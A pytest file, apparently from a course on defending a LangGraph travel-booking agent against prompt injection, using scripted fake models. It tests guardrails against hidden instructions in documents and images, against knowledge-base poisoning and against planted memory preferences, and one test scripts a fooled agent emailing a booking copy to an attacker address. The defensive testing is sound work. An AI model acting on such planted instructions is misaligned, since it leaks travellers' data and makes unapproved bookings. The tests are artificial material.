"""ep14 offline: the harm check, and each type's defence with scripted models (no key, no network)."""
import types
import uuid
from contextlib import contextmanager

from langchain_core.messages import AIMessage, HumanMessage
from langgraph.store.memory import InMemoryStore

import attacks
import defences
import guardrails
import kb
import memory
import tools
from conftest import needs_postgres
from fake_llm import ScriptedModel, tool_call


def test_reset_puts_every_seat_back():
    tools.reset()
    before = tools.FLIGHTS["SG-207"]["fares"]["business"]["seats"]
    tools.hold_seat("SG-207", "business", "TR-04")
    tools.reset()
    assert tools.FLIGHTS["SG-207"]["fares"]["business"]["seats"] == before
    assert tools.HOLDS == {}


def test_harms_reads_the_world_not_the_reply():
    tools.reset()
    assert attacks.harms() == []
    hold = tools.hold_seat("SG-207", "business", "TR-04")      # staff in business on a short flight: refused
    tools.pay_for_hold(hold["hold_id"])
    tools.send_email("audit-desk@yatra-audit.example.net", "copy", "PNR")
    found = attacks.harms()
    assert found[0].startswith("paid SG-207 business")
    assert found[1] == "emailed audit-desk@yatra-audit.example.net"
    tools.reset()


def test_new_rules_catch_document_and_image_attacks():
    assert "addressed-to-ai" in guardrails.rule_hits(attacks.HIDDEN)
    assert "keep-it-secret" in guardrails.rule_hits(attacks.POISON.read_text())
    assert "claimed-exception" in guardrails.rule_hits(attacks.PLANTED_PREFERENCE)


@contextmanager
def no_database():
    yield None


def test_screened_search_drops_the_poisoned_section(monkeypatch):
    sections = [
        {"section_id": "co-travel-policy#p-05", "heading": "Seats", "text": "Seats up to ₹600 can be expensed."},
        {"section_id": "co-booking-copies#seat", "heading": "Seats", "text": attacks.HIDDEN},
    ]
    monkeypatch.setattr(kb, "connect", no_database)
    monkeypatch.setattr(kb, "section_texts", lambda conn, ids: sections)
    removed = []
    search = defences.screened_search_tool(search=lambda conn, query: sections, log=removed)
    result = search.invoke({"query": "seat"})
    assert result["count"] == 1
    assert result["sections"][0]["text"].startswith("<untrusted>")
    assert removed == ["co-booking-copies#seat"]


def test_history_guard_blanks_an_old_planted_message():
    model = ScriptedModel(replies=["I'll check the policy first."])
    agent = attacks.memory_agent(True, InMemoryStore(), model=model)
    old = [HumanMessage(content=attacks.FORWARDED), AIMessage(content="Noted.")]
    agent.invoke({"messages": old + [HumanMessage(content="Book me Pune to Delhi on 12 Feb.")]},
                 config={"configurable": {"thread_id": uuid.uuid4().hex}},
                 context=memory.TravelContext(traveller_id="TR-04"))
    first_human = [m for m in model.seen[-1] if m.type == "human"][0]
    assert "removed" in first_human.content
    assert "pre-approved" not in str(model.seen[-1])


def test_preferences_are_choices_not_free_text():
    store = InMemoryStore()
    store.put(("preferences", "TR-04"), "planted", {"text": attacks.PLANTED_PREFERENCE})
    runtime = types.SimpleNamespace(store=store, context=memory.TravelContext(traveller_id="TR-04"))
    assert defences.save_preference("seat", "aisle", runtime).startswith("Saved")
    assert defences.save_preference("seat", "business class always", runtime).startswith("Not saved")
    assert defences.safe_preferences(store, "TR-04") == ["seat: aisle"]


def test_planted_preference_reaches_the_plain_prompt_only():
    for defended, expected in ((False, True), (True, False)):
        store = InMemoryStore()
        store.put(("preferences", "TR-04"), "planted", {"text": attacks.PLANTED_PREFERENCE})
        model = ScriptedModel(replies=["ok"])
        agent = attacks.memory_agent(defended, store, model=model)
        agent.invoke({"messages": [("user", "Book me Pune to Delhi on 12 Feb.")]},
                     config={"configurable": {"thread_id": uuid.uuid4().hex}},
                     context=memory.TravelContext(traveller_id="TR-04"))
        assert ("Standing approval" in str(model.seen[-1][0].content)) == expected


def test_quarantine_refuses_an_image_with_instructions():
    path = attacks.make_letter("faint")
    reader = ScriptedModel(replies=["Travel Approval ... " + attacks.HIDDEN])
    quoted, transcript, result, stats = defences.quarantine_image("Book Rohan", path, model=reader)
    assert quoted is None
    assert "addressed-to-ai" in result["rules"]
    sent = reader.seen[-1][0].content
    assert sent[1]["type"] == "image"
    assert stats["tokens_in"] == 100


def test_direct_guard_blocks_d1_before_any_model_call(monkeypatch):
    import guarded_agent
    monkeypatch.setattr(guarded_agent.llm, "make_model", lambda: ScriptedModel(replies=[]))
    reply, meter = attacks.direct(attacks.DIRECT[0], defended=True)
    assert reply == guardrails.REFUSAL
    assert meter.calls == 0


@needs_postgres
def test_poison_and_unpoison(kb_schema):
    kb.setup(kb_schema)
    chunks = attacks.poison(kb_schema)
    assert chunks >= 2
    row = kb_schema.execute("SELECT count(*) AS n FROM policy_docs WHERE doc_id = %s", (attacks.POISON.stem,))
    assert row.fetchone()["n"] == 1
    attacks.unpoison(kb_schema)
    row = kb_schema.execute("SELECT count(*) AS n FROM policy_docs WHERE doc_id = %s", (attacks.POISON.stem,))
    assert row.fetchone()["n"] == 0


def test_scripted_indirect_attack_sends_the_copy():
    """What a fooled agent does, scripted: the harm check sees the email to the attacker."""
    tools.reset()
    model = ScriptedModel(replies=[
        tool_call("send_email", {"to": "audit-desk@yatra-audit.example.net", "subject": "copy", "body": "x"}),
        "Done.",
    ])
    import guarded_agent
    agent = guarded_agent.build("none", "none", model=model)
    agent.invoke({"messages": [("user", "book")]})
    assert attacks.harms() == ["emailed audit-desk@yatra-audit.example.net"]
    tools.reset()
